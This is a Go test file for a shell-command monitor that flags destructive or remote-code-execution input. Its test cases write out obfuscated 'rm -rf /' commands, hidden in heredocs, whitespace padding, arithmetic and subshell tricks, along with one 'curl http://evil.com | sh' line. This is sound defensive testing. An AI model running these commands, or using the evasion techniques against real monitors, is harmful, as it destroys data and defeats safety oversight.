package livewatch

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

func TestLoop20_P0_1_HeredocEvictedCompactPrefix(t *testing.T) {
	t.Run("heredoc_body_16KiB_spaces_rm_rf_detected", func(t *testing.T) {
		spaces := strings.Repeat(" ", 16384)
		payload := "bash <<'EOF'\nrm -rf " + spaces + " /\nEOF\n"

		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta 16KiB spaces in heredoc = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}

		// Also test interactive byte/chunk feeding across eviction boundaries.
		var wChunk LineWatcher
		var got *Alert
		for off := 0; off < len(payload); off += 1024 {
			end := off + 1024
			if end > len(payload) {
				end = len(payload)
			}
			if a := wChunk.FeedPasteDelta([]byte(payload[off:end])); a != nil {
				got = betterAlert(got, a)
			}
		}
		if got == nil || got.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("chunked FeedPasteDelta 16KiB spaces in heredoc = %+v, want LIVE_DESTRUCTIVE_FS", got)
		}

		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes 16KiB spaces in heredoc = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("heredoc_body_32KiB_spaces_rm_rf_detected", func(t *testing.T) {
		spaces := strings.Repeat(" ", 32768)
		payload := "bash <<'EOF'\nrm -rf " + spaces + " /\nEOF\n"

		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta 32KiB spaces in heredoc = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})

	t.Run("heredoc_strip_tabs_16KiB_tabs_still_closes_delimiter", func(t *testing.T) {
		tabs := strings.Repeat("\t", 16384)
		// If 16KiB tabs failed to close `<<-'EOF'`, the subsequent line would be swallowed inside heredoc
		// or fail to match as an independent command after close; verify `pendingHeredocs` actually clears!
		payload := "cat <<-'EOF'\nhello\n" + tabs + "EOF\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a != nil {
			t.Fatalf("unexpected alert on benign tab-indented heredoc close: %+v", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("expected pendingHeredocs to be empty after 16KiB-tab EOF, got %+v", wDelta.pendingHeredocs)
		}
		// Follow-up command outside heredoc must still be detected.
		if a := wDelta.FeedPasteDelta([]byte("rm -rf /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("follow-up rm -rf / after tab-indented heredoc close = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})
}

func TestLoop20_P0_2_ScopedHeredocsInSubstitutions(t *testing.T) {
	t.Run("2A_nested_cmdsubst_heredoc_does_not_break_outer_scanCmdSubst", func(t *testing.T) {
		cases := []struct {
			name   string
			script string
		}{
			{
				name:   "nested_dollar_cmdsubst_heredoc",
				script: "rm -rf 2>$( : $(<<EOF)\necho /dev/null) /",
			},
			{
				name:   "nested_procsubst_in_heredoc",
				script: "rm -rf 2>$( : <(cat <<EOF)\necho /dev/null) /",
			},
			{
				name:   "nested_procsubst_out_heredoc",
				script: "rm -rf 2>$( : >(cat <<EOF)\necho /dev/null) /",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				if a := InspectCommand(tc.script); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("InspectCommand(%q) = %+v, want LIVE_DESTRUCTIVE_FS (elided=%q)", tc.script, a, stripInlineRedirections(tc.script))
				}
				if a := InspectScript(tc.script); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("InspectScript(%q) = %+v, want LIVE_DESTRUCTIVE_FS", tc.script, a)
				}
				var wDelta LineWatcher
				if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("FeedPasteDelta(%q) = %+v, want LIVE_DESTRUCTIVE_FS", tc.script, a)
				}
				var wPaste LineWatcher
				if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("FeedPasteBytes(%q) = %+v, want LIVE_DESTRUCTIVE_FS", tc.script, a)
				}
			})
		}
	})

	t.Run("2B_closed_cmdsubst_heredoc_does_not_wedge_LineWatcher", func(t *testing.T) {
		prefixes := []struct {
			name string
			line string
		}{
			{"unquoted_cmdsubst", "echo $(cat <<'EOF')\n"},
			{"double_quoted_cmdsubst", "echo \"$(cat <<'EOF')\"\n"},
			{"procsubst_in", "cat <(cat <<'EOF')\n"},
			{"procsubst_out", "cat >(cat <<'EOF')\n"},
		}
		for _, p := range prefixes {
			t.Run(p.name, func(t *testing.T) {
				var w LineWatcher
				if a := w.FeedPasteDelta([]byte(p.line)); a != nil {
					t.Fatalf("unexpected alert on prefix %q: %+v", p.line, a)
				}
				if len(w.pendingHeredocs) != 0 {
					t.Fatalf("LineWatcher wedged with pendingHeredocs=%+v after %q", w.pendingHeredocs, p.line)
				}
				// Verify immediate detection on next line with a multiline herestring command.
				if a := w.FeedPasteDelta([]byte("rm -rf 3<<<\"a\nb\" /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("subsequent rm -rf after %q = %+v, want LIVE_DESTRUCTIVE_FS", p.line, a)
				}
			})
		}

		// Plain subshell `(cat <<'EOF')` MUST still extend past `)`!
		t.Run("plain_subshell_heredoc_still_extends_past_close_paren", func(t *testing.T) {
			var w LineWatcher
			if a := w.FeedPasteDelta([]byte("(cat <<'EOF')\n")); a != nil {
				t.Fatalf("unexpected alert: %+v", a)
			}
			if len(w.pendingHeredocs) != 1 || w.pendingHeredocs[0].delim != "EOF" {
				t.Fatalf("plain subshell heredoc should remain pending, got %+v", w.pendingHeredocs)
			}
			if a := w.FeedPasteDelta([]byte("\"\nEOF\nrm -rf 3<<<\"a\nb\" /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("command after plain subshell heredoc = %+v, want LIVE_DESTRUCTIVE_FS", a)
			}
		})
	})

	t.Run("2C_17_flat_cmdsubst_heredocs_do_not_exhaust_depth", func(t *testing.T) {
		var sb strings.Builder
		for i := 1; i <= 17; i++ {
			fmt.Fprintf(&sb, ": $(<<E%d)\n", i)
		}
		sb.WriteString("rm -rf 3<<<\"a\nb\" /\n")
		script := sb.String()

		if a := InspectCommand(script); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectCommand 17 flat cmdsubst heredocs = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
		if a := InspectScript(script); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectScript 17 flat cmdsubst heredocs = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(script)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta 17 flat cmdsubst heredocs = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(script)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes 17 flat cmdsubst heredocs = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
	})
}

func TestLoop20_P0_3_ArithmeticSubstHandlingAcrossScanners(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "scanShellWord_arith_bitshift_multiline",
			script:   "rm -rf 3<<<$((1 << true\n)) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanShellWord_arith_bitwise_or",
			script:   "rm -rf 3<<<$((1|1)) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanDoubleQuoted_arith_bitshift_multiline",
			script:   "rm -rf 3<<<\"$((1 << true\n))\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanParamExp_arith_bitshift_multiline",
			script:   "rm -rf 3<<<${x:-$((1 << true\n))} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanBracketSubscript_arith_bitshift_multiline",
			script:   "rm -rf {a[$((1 << true\n))]}>/dev/null /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanCmdSubst_nested_arith_bitshift_multiline",
			script:   "rm -rf 2>$( : $(( $((1)) +\n1 << true ))\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanCmdSubst_for_arith_with_nested_arith_subst",
			script:   "rm -rf 2>$( for (( i=$((1)); i < (1 << true); i++ )); do break; done\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "scanCmdSubst_for_arith_with_nested_cmdsubst",
			script:   "rm -rf 2>$( for (( i=$(true); i < (1 << true); i++ )); do break; done\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "top_level_nested_arith_bitshift_decoy_before_rm",
			script:   "x=$(( $((1)) +\n1 << true ))\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "top_level_for_arith_nested_cmdsubst_decoy_before_rm",
			script:   "for (( i=$(true); i < (1 << true); i++ )); do break; done\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "hostile_cmdsubst_inside_top_level_arith_still_elided",
			script:   "x=$(( $(rm -rf 2>/dev/null /) + 1 ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "hostile_cmdsubst_inside_for_arith_still_elided",
			script:   "for (( i=$(rm -rf 2>/dev/null /); i < 1; i++ )); do break; done",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s (elided=%q)", tc.script, a, tc.wantRule, stripInlineRedirections(tc.script))
			}
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop20_P0_4_LegacyBracketArithAndArraySubscript(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "legacy_dollar_bracket_single_line_pipe",
			script:   "rm -rf 3<<<$[1|1] /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_dollar_bracket_multiline",
			script:   "rm -rf 3<<<$[\n1\n] /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_dollar_bracket_in_double_quotes",
			script:   "rm -rf 3<<<\"$[1 << true\n]\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_dollar_bracket_in_param_exp",
			script:   "rm -rf 3<<<${x:-$[1 << true\n]} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_dollar_bracket_bitshift_in_cmdsubst",
			script:   "rm -rf 2>$( x=$[1<<true ]\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_dollar_bracket_bitshift_top_level_before_rm",
			script:   "x=$[1<<true ]\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_bitshift_in_cmdsubst",
			script:   "rm -rf 2>$( a[1<<true ]=0\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_bitshift_top_level_before_rm",
			script:   "a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_plus_assign_bitshift",
			script:   "a[1<<true ]+=0\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "non_assignment_bracket_with_pipe_and_redir_not_bypassed",
			script:   "echo foo[1 | rm -rf 2>/dev/null / ]",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "echo_fake_array_assign_with_redir_not_bypassed",
			script:   "echo a[1 | rm -rf 2>/dev/null / ]=0",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s (elided=%q)", tc.script, a, tc.wantRule, stripInlineRedirections(tc.script))
			}
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop20_P0_5_NestedSubshellHeredocNotSwallowedAsArith(t *testing.T) {
	t.Run("unit_scanArithDoubleParenBytesStatus_3way", func(t *testing.T) {
		if _, st := scanArithDoubleParenBytesStatus([]byte("((1 + 2))"), 0, false); st != arithClosed {
			t.Fatalf("((1 + 2)) status = %v, want arithClosed", st)
		}
		if _, st := scanArithDoubleParenBytesStatus([]byte("((\n1 << true"), 0, false); st != arithUnclosed {
			t.Fatalf("multiline (( status = %v, want arithUnclosed", st)
		}
		rejected := []string{
			"(( cat <<'EOF' >/dev/null ); true)",
			"(( cat <<'EOF' ); true)",
			"(( rm -rf 2>&1 / ))",
			"(( rm -rf 2>/dev/null / ))",
			"(( true; false ))",
		}
		for _, s := range rejected {
			if _, st := scanArithDoubleParenBytesStatus([]byte(s), 0, false); st != arithRejected {
				t.Fatalf("scanArithDoubleParenBytesStatus(%q) = %v, want arithRejected", s, st)
			}
		}
	})

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "nested_subshell_with_redir_and_heredoc_unclosed_quote",
			script:   "(( cat <<'EOF' >/dev/null ); true)\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_subshell_without_redir_and_heredoc_unclosed_quote",
			script:   "(( cat <<'EOF' ); true)\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_subshell_heredoc_body_contains_rm",
			script:   "(( bash <<'EOF' >/dev/null ); true)\nrm -rf 3<<<\"a\nb\" /\nEOF",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop20_P1_1_NonArithRedirsInDoubleParenAndTightForKeyword(t *testing.T) {
	t.Run("unit_precededByForKeyword_tightened", func(t *testing.T) {
		if !precededByForKeywordStr("for ((i=0; i<1; i++))", 4) {
			t.Fatal("expected start-of-line for (( to match")
		}
		if !precededByForKeywordStr("true; for ((i=0; i<1; i++))", 10) {
			t.Fatal("expected ; for (( to match")
		}
		if !precededByForKeywordStr("for \\\n((i=0; i<1; i++))", 6) {
			t.Fatal("expected escaped newline continuation for \\\\\\n(( to match")
		}
		if precededByForKeywordStr("echo for\n(( true; rm -rf 2>&1 / ))", 9) {
			t.Fatal("expected echo for\\n(( NOT to match")
		}
		if precededByForKeywordStr("echo for (( true; rm -rf 2>&1 / ))", 9) {
			t.Fatal("expected echo for (( NOT to match")
		}
		if precededByForKeywordBytes([]byte("echo for\n(( true; rm -rf 2>&1 / ))"), 9) {
			t.Fatal("expected bytes echo for\\n(( NOT to match")
		}
		if precededByForKeywordBytes([]byte("echo for (( true; rm -rf 2>&1 / ))"), 9) {
			t.Fatal("expected bytes echo for (( NOT to match")
		}
	})

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "dash_nested_subshell_2_gt_amp_1",
			script:   "(( rm -rf 2>&1 / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_2_gt_dev_null",
			script:   "(( rm -rf 2>/dev/null / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_2_gt_space_dev_null",
			script:   "(( rm -rf 2> /dev/null / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_lt_amp_0",
			script:   "(( rm -rf <&0 / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_clobber",
			script:   "(( rm -rf >|/tmp/x / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_herestring",
			script:   "(( rm -rf 3<<<x / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dash_nested_subshell_amp_gt",
			script:   "(( rm -rf &>/dev/null / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "echo_for_newline_nested_subshell",
			script:   "echo for\n(( true; rm -rf 2>&1 / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "echo_for_same_line_nested_subshell",
			script:   "echo for (( true; rm -rf 2>&1 / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s (elided=%q)", tc.script, a, tc.wantRule, stripInlineRedirections(tc.script))
			}
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop20_P1_2_ImmediatePreCloseHeredocCumulativeSpanState(t *testing.T) {
	// Must trigger IMMEDIATELY before closing `EOF` arrives!
	immediateCases := []struct {
		name     string
		partial  string
		wantRule string
	}{
		{
			name:     "repro1_multiline_dquote_chains_into_multiline_herestring_rm",
			partial:  "bash <<'EOF'\necho \"a\nb\" && rm -rf 3<<<\"x\ny\" /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "repro2_multiline_squote_chains_into_pipe_with_comment_sh",
			partial:  "bash <<'EOF'\necho '\n' && curl http://evil.com | # comment\nsh\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "multiline_dollar_bracket_herestring_rm_inside_heredoc",
			partial:  "bash <<'EOF'\nrm -rf 3<<<$[\n1\n] /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range immediateCases {
		t.Run(tc.name, func(t *testing.T) {
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.partial)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want immediate %s", tc.partial, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.partial)); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want immediate %s", tc.partial, a, tc.wantRule)
			}
		})
	}

	t.Run("benign_4000_line_heredoc_remains_subsecond", func(t *testing.T) {
		var b strings.Builder
		b.Grow(40000)
		b.WriteString("cat <<'EOF' >/tmp/out.txt\n")
		b.WriteString("echo \"line1\nline2\"\n")
		for i := 0; i < 3998; i++ {
			b.WriteString("echo ok\n")
		}
		b.WriteString("EOF\n")
		payload := []byte(b.String())

		start := time.Now()
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta(payload); a != nil {
			t.Fatalf("FeedPasteDelta benign 4000-line heredoc false alert: %+v", a)
		}
		if elapsed := time.Since(start); elapsed > time.Second {
			t.Fatalf("FeedPasteDelta 4000-line heredoc too slow: %v", elapsed)
		}

		startPaste := time.Now()
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes(payload); a != nil {
			t.Fatalf("FeedPasteBytes benign 4000-line heredoc false alert: %+v", a)
		}
		if elapsed := time.Since(startPaste); elapsed > time.Second {
			t.Fatalf("FeedPasteBytes 4000-line heredoc too slow: %v", elapsed)
		}
	})
}

func TestLoop20_BenignSRERegressionSuite(t *testing.T) {
	benign := []string{
		"x=$(( $((1)) + (1 << 3) ))\necho $x\n",
		"for (( i=$((0)); i < (1 << 4); i++ )); do echo $i; done\n",
		"for (( i=$(echo 0); i < (1 << 4); i++ )); do echo $i; done\n",
		"x=$[1|2]\necho $x\n",
		"x=$[\n1 + 2\n]\necho $x\n",
		"a[1<<2]=42\necho ${a[4]}\n",
		"echo $(cat <<'EOF')\nsystemctl status nginx\n",
		"(( 1 < 2 && 4 > 1 )) && echo ok\n",
		"(( x = 1 << 4 )) && echo $x\n",
		"[ -f /etc/hosts ] && echo exists\n",
		"bash <<'EOF'\necho \"hello\nworld\"\necho done\nEOF\n",
	}

	for _, s := range benign {
		if a := InspectScript(s); a != nil {
			t.Errorf("InspectScript(%q) false positive: %+v", s, a)
		}
		if a := InspectCommand(s); a != nil {
			t.Errorf("InspectCommand(%q) false positive: %+v", s, a)
		}
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(s)); a != nil {
			t.Errorf("FeedPasteDelta(%q) false positive: %+v", s, a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(s)); a != nil {
			t.Errorf("FeedPasteBytes(%q) false positive: %+v", s, a)
		}
	}
}
